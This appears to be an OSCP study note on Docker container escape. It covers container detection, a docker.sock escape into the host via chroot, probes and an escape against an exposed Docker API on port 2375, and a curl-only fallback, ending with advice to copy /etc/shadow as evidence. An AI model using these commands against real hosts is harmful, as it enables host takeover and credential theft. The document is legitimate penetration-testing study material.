---
title: Docker and container escape
description: Detect a container, then break out to the host via a mounted Docker
  socket or an exposed Docker API (2375), with raw-API fallbacks.
tags:
  - oscp
  - techniques
  - linux
  - privilege-escalation
  - containers
  - docker
---

# Docker and container escape

[[OSCP/04-Linux-Escalation/README|Phase guide]] · [[OSCP/04-Linux-Escalation/Linux-Privilege-Escalation|Privesc overview]]

If the shell you landed in is a container, the goal shifts from "root in this box" to "root on the host". A mounted Docker socket or an exposed Docker API usually gets you there directly.

## Confirm you are in a container

```bash
cat /proc/1/cgroup                           # container cgroup context (docker/lxc/kube markers)
test -f /.dockerenv && echo "inside docker"  # Docker marker file
find / -name docker.sock 2>/dev/null         # mounted Docker socket -> escape path
ip route                                      # default gateway = likely Docker host
cat /etc/hosts                                # Docker host aliases and internal DNS
```

## Escape via a mounted Docker socket

If `/var/run/docker.sock` is reachable from inside the container, you control the host's Docker daemon (root). Mount the host filesystem into a new container and `chroot` into it:

```bash
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host alpine chroot /host sh
```

## Escape via an exposed Docker API (TCP 2375)

An unauthenticated Docker API on the host is the same primitive over the network:

```bash
curl -s http://<DOCKER_HOST>:2375/_ping                     # test unauthenticated API
curl -s http://<DOCKER_HOST>:2375/version                   # engine and API version
curl -s http://<DOCKER_HOST>:2375/info                      # host info
curl -s "http://<DOCKER_HOST>:2375/containers/json?all=1"   # list all containers
curl -s http://<DOCKER_HOST>:2375/images/json              # list cached images

docker -H tcp://<DOCKER_HOST>:2375 run --rm -it -v /:/host alpine chroot /host sh          # escape via exposed API
docker -H tcp://<DOCKER_HOST>:2375 run --rm -v /mnt/host/c:/host alpine ls /host/Users     # enumerate Windows host (WSL2)
```

## Raw-API fallback (no docker client)

When the `docker` binary is not available, drive the API with `curl`: create a container that bind-mounts a host path, start it, read its logs, remove it.

```bash
cat > /tmp/docker-mount.json <<'EOF'
{
  "Image": "alpine:latest",
  "Cmd": ["/bin/sh", "-c", "<COMMAND>"],
  "HostConfig": {
    "Binds": ["<HOST_PATH>:/mnt/host"]
  }
}
EOF
curl -s -X POST -H "Content-Type: application/json" -d @/tmp/docker-mount.json "http://<DOCKER_HOST>:2375/containers/create?name=<CONTAINER>"
curl -s -X POST "http://<DOCKER_HOST>:2375/containers/<CONTAINER>/start"
curl -s "http://<DOCKER_HOST>:2375/containers/<CONTAINER>/logs?stdout=1&stderr=1" | strings   # strip log framing
curl -s -X DELETE "http://<DOCKER_HOST>:2375/containers/<CONTAINER>?force=1"                   # clean up
```

## Notes for the report

Record how you detected the container, the escape primitive (socket path or API endpoint), and any container you created so you can account for it in cleanup. The chroot gives you the host filesystem as root; drop a copy of the host's `/etc/shadow` or the target flag as evidence rather than leaving your container running.
